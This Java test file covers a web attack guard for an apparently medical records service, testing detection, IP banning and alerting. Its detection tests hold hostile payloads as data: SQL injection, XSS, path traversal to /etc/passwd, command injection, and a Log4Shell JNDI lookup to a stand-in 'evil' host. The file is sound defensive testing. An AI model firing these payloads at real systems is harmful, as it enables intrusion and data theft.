package com.medabe.storage;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.ArgumentMatchers.*;
import static org.mockito.Mockito.*;

import com.medabe.storage.domain.SecurityEvent;
import com.medabe.storage.guard.AlertNotifier;
import com.medabe.storage.guard.AttackRules;
import com.medabe.storage.guard.GuardProps;
import com.medabe.storage.guard.WebGuardService;
import com.medabe.storage.service.EventService;
import com.sun.net.httpserver.HttpServer;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.time.Clock;
import java.time.Duration;
import java.time.Instant;
import java.time.ZoneId;
import java.time.ZoneOffset;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CopyOnWriteArrayList;
import org.junit.jupiter.api.Test;
import tools.jackson.databind.ObjectMapper;

class WebGuardTest {
    /** Dong ho tua duoc de kiem het han khoa va cua so dem. */
    static final class Tick extends Clock {
        Instant now = Instant.parse("2026-12-07T03:00:00Z");
        @Override public Instant instant() { return now; }
        @Override public ZoneId getZone() { return ZoneOffset.UTC; }
        @Override public Clock withZone(ZoneId z) { return this; }
        void add(Duration d) { now = now.plus(d); }
    }

    static GuardProps props(String mode, String allow, String webhook, String telegramApi) {
        return new GuardProps(mode, allow, false, 50, 10, 5, 300, 20, 60, 8, 60, 15,
                false, telegramApi == null ? "" : "123:token-bi-mat", telegramApi == null ? "" : "42", telegramApi == null ? "" : telegramApi, webhook == null ? "" : webhook, 5, 20, "");
    }

    final Tick clock = new Tick();
    final EventService events = mock(EventService.class);
    final WebGuardService guard = new WebGuardService(props("block", "10.0.0.99", null, null), events, clock);
    final AttackRules rules = AttackRules.load();

    static AttackRules.Input get(String path, String query) { return new AttackRules.Input("GET", path, query, "Mozilla/5.0", List.of("Mozilla/5.0")); }

    String hit(AttackRules.Input in) { return rules.match(in).map(AttackRules.Rule::id).orElse(null); }

    @Test void detectsCommonWebAttacks() {
        assertEquals("SQLI", hit(get("/api/records", "patientIdx=1%27%20UNION%20SELECT%20password%20FROM%20users--")));
        assertEquals("SQLI", hit(get("/api/records", "id=1+or+1=1")));
        assertEquals("SQLI", hit(get("/api/records", "u=%27%20or%20%27a%27%3D%27a")));
        assertEquals("SQLI", hit(get("/api/records", "id=1%3B%20SELECT%20SLEEP(5)")));
        assertEquals("XSS", hit(get("/api/records", "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E")));
        assertEquals("XSS", hit(get("/api/records", "q=<img src=x onerror=alert(1)>")));
        assertEquals("DUYET_THU_MUC", hit(get("/api/app/..%2F..%2F..%2Fetc%2Fpasswd", null)));
        assertEquals("DUYET_THU_MUC", hit(get("/api/records", "f=%252e%252e%252fwindows%252fwin.ini")));
        assertEquals("CHEN_LENH", hit(get("/api/records", "ip=1.1.1.1%3Bwhoami")));
        assertEquals("LOG4SHELL", hit(new AttackRules.Input("GET", "/api/config", null, "x", List.of("${jndi:ldap://evil/a}"))));
        assertEquals("SPRING4SHELL", hit(get("/api/config", "class.module.classLoader.resources.context=1")));
        assertEquals("DO_TIM", hit(get("/.env", null)));
        assertEquals("DO_TIM", hit(get("/wp-login.php", null)));
        assertEquals("CONG_CU_QUET", hit(new AttackRules.Input("GET", "/api/config", null, "sqlmap/1.8#stable", List.of())));
        assertEquals("PHUONG_THUC_CAM", hit(new AttackRules.Input("TRACE", "/api/config", null, "x", List.of())));
    }

    @Test void doesNotFlagTheApplicationsOwnTraffic() {
        String[][] ok = {
                {"/api/records", "patientIdx=9f2c1d0a8b7e6f5a4c3b2a1908f7e6d5"},
                {"/api/records", "patientCode=999000000001&type=hanhchinh"},
                {"/api/records/version", "patientIdx=abcdef0123456789"},
                {"/api/headers/hc:TRUONG-A:2026W49", null},
                {"/api/v2/admin/audit", "limit=1000"},
                {"/api/v2/admin/headers", "tatca=true"},
                {"/api/search", "q=Nguy%E1%BB%85n%20Th%E1%BB%8B%20%C3%81nh"},
                {"/api/search", "q=O%27Brien"},
                {"/api/search", "q=h%E1%BB%93%20s%C6%A1%20or%20phi%E1%BA%BFu"},
                {"/api/search", "q=union%20station"},
                {"/api/app/user/latest", null},
                {"/api/v2/auth/challenge", "username=bsnhi01"},
        };
        for (String[] p : ok) assertNull(hit(get(p[0], p[1])), p[0] + "?" + p[1]);
        for (String ua : List.of("node", "undici", "Java-http-client/25", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36 Electron/44.0"))
            assertNull(hit(new AttackRules.Input("POST", "/api/records", null, ua, List.of(ua, "vi-VN,vi;q=0.9", "https://localhost:5443/"))), ua);
    }

    @Test void highSeverityBlocksAndBansImmediatelyAndEscalates() {
        String ip = "192.168.1.66";
        assertTrue(guard.inspect(ip, get("/.env", null), false));
        assertEquals(15 * 60, guard.blockedSeconds(ip));
        verify(events).record(eq("web-guard"), eq("WEB_IP_BLOCKED"), eq("CRITICAL"), anyString(), eq(ip), isNull());
        verify(events).record(eq("web-guard"), eq("WEB_ATTACK"), eq("CRITICAL"), contains("DO_TIM"), eq(ip), isNull());
        clock.add(Duration.ofMinutes(16));
        assertEquals(0, guard.blockedSeconds(ip), "hết hạn thì tự mở");
        guard.inspect(ip, get("/.env", null), false);
        assertEquals(60 * 60, guard.blockedSeconds(ip), "tái phạm: x4");
        clock.add(Duration.ofMinutes(61));
        guard.inspect(ip, get("/.env", null), false);
        assertEquals(24 * 3600, guard.blockedSeconds(ip), "lần ba: 24 giờ");
        assertTrue(guard.unblock(ip, "admin"));
        assertEquals(0, guard.blockedSeconds(ip));
    }

    @Test void mediumSeverityBansOnlyOnTheThirdTime() {
        String ip = "192.168.1.67";
        var xss = get("/api/records", "q=%3Cscript%3E");
        assertTrue(guard.inspect(ip, xss, false), "vẫn chặn từng yêu cầu");
        assertTrue(guard.inspect(ip, xss, false));
        assertEquals(0, guard.blockedSeconds(ip));
        guard.inspect(ip, xss, false);
        assertTrue(guard.blockedSeconds(ip) > 0);
    }

    @Test void neverBansTheServerItselfAllowListedOrTrustedComponentsButStillRejectsTheBadRequest() {
        for (String ip : List.of("127.0.0.1", "::1", "10.0.0.99")) {
            assertTrue(guard.inspect(ip, get("/.env", null), false), ip);
            assertEquals(0, guard.blockedSeconds(ip), ip);
        }
        assertTrue(guard.inspect("192.168.1.70", get("/.env", null), true));
        assertEquals(0, guard.blockedSeconds("192.168.1.70"));
    }

    @Test void monitorModeRecordsButNeverBlocks() {
        var watch = new WebGuardService(props("monitor", "", null, null), events, clock);
        assertFalse(watch.inspect("192.168.1.80", get("/.env", null), false));
        assertEquals(0, watch.blockedSeconds("192.168.1.80"));
        verify(events).record(eq("web-guard"), eq("WEB_ATTACK"), eq("CRITICAL"), anyString(), eq("192.168.1.80"), isNull());
        var off = new WebGuardService(props("off", "", null, null), mock(EventService.class), clock);
        assertFalse(off.inspect("192.168.1.80", get("/.env", null), false));
    }

    @Test void behaviourPasswordGuessingScanningAndFlooding() {
        for (int i = 0; i < 4; i++) guard.observe("192.168.2.1", "/api/v2/auth/login", 401, false);
        assertEquals(0, guard.blockedSeconds("192.168.2.1"), "dưới ngưỡng: người dùng gõ sai vài lần không bị khoá");
        guard.observe("192.168.2.1", "/api/v2/auth/login", 401, false);
        assertTrue(guard.blockedSeconds("192.168.2.1") > 0);

        for (int i = 0; i < 8; i++) guard.observe("192.168.2.2", "/khong-co-" + i, 404, false);
        assertTrue(guard.blockedSeconds("192.168.2.2") > 0);

        boolean refused = false;
        for (int i = 0; i < 60; i++) refused |= guard.inspect("192.168.2.3", get("/api/config", null), false);
        assertTrue(refused);
        assertTrue(guard.blockedSeconds("192.168.2.3") > 0);

        // đã quá cửa sổ thời gian thì không cộng dồn
        for (int i = 0; i < 4; i++) guard.observe("192.168.2.4", "/api/v2/auth/login", 401, false);
        clock.add(Duration.ofMinutes(6));
        guard.observe("192.168.2.4", "/api/v2/auth/login", 401, false);
        assertEquals(0, guard.blockedSeconds("192.168.2.4"));
    }

    @Test void repeatedAttacksFromOneAddressDoNotFloodTheEventLog() {
        for (int i = 0; i < 30; i++) guard.inspect("127.0.0.1", get("/.env", null), false);
        verify(events, times(1)).record(eq("web-guard"), eq("WEB_ATTACK"), anyString(), anyString(), anyString(), isNull());
    }

    @Test void webTierReportOnlyFromServiceSourceBansHereToo() {
        SecurityEvent e = new SecurityEvent();
        e.source = "web:giao-dien"; e.type = "WEB_IP_BLOCKED"; e.subject = "192.168.3.3"; e.severity = "CRITICAL";
        guard.onExternal(new EventService.SecurityEventRecorded(e));
        assertTrue(guard.blockedSeconds("192.168.3.3") > 0);
        e.source = "node:SoYTe"; e.subject = "192.168.3.4";
        guard.onExternal(new EventService.SecurityEventRecorded(e));
        assertEquals(0, guard.blockedSeconds("192.168.3.4"), "nút cấp khoá (token riêng) không ra lệnh khoá được");
    }

    @Test void emergencyAlertGoesToWebhookAndTelegramWithoutInternalDetailAndIsDeduplicated() throws Exception {
        var got = new CopyOnWriteArrayList<String>();
        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        server.createContext("/", ex -> {
            got.add(ex.getRequestURI().getPath() + " " + java.net.URLDecoder.decode(new String(ex.getRequestBody().readAllBytes(), StandardCharsets.UTF_8), StandardCharsets.UTF_8));
            ex.sendResponseHeaders(200, -1);
            ex.close();
        });
        server.start();
        try {
            String base = "http://127.0.0.1:" + server.getAddress().getPort();
            var notifier = new AlertNotifier(props("block", "", base + "/hook", base), new ObjectMapper(), clock);
            SecurityEvent e = new SecurityEvent();
            e.ts = clock.instant(); e.type = "WEB_ATTACK"; e.severity = "CRITICAL"; e.subject = "192.168.9.9";
            e.detail = "ip=192.168.9.9 | GET /api/records?patientCode=999000000001 thiet bi \"May cua BS Lan\"";
            notifier.onEvent(new EventService.SecurityEventRecorded(e));
            e.type = "WEB_IP_BLOCKED";                       // cùng sự cố, cùng IP => không báo lần hai
            notifier.onEvent(new EventService.SecurityEventRecorded(e));
            for (int i = 0; i < 100 && got.size() < 2; i++) Thread.sleep(50);
            Thread.sleep(200);
            assertEquals(2, got.size(), got.toString());     // 1 telegram + 1 webhook
            assertTrue(got.stream().anyMatch(s -> s.startsWith("/bot123:token-bi-mat/sendMessage") && s.contains("chat_id=42")), got.toString());
            for (String s : got) {
                assertTrue(s.contains("192.168.9.9"), s);
                assertFalse(s.contains("999000000001"), "không gửi mã bệnh nhân ra ngoài");
                assertFalse(s.contains("BS Lan"), "không gửi chi tiết sự kiện ra ngoài");
            }
            // sự kiện không nghiêm trọng thì không gọi ai
            got.clear(); e.severity = "WARN"; e.subject = "192.168.9.10";
            notifier.onEvent(new EventService.SecurityEventRecorded(e));
            Thread.sleep(200);
            assertTrue(got.isEmpty());
            // gửi thử trả kết quả từng kênh
            List<Map<String, Object>> r = notifier.test();
            assertTrue(r.stream().allMatch(m -> Boolean.TRUE.equals(m.get("ok"))), r.toString());
        } finally {
            server.stop(0);
        }
    }
}
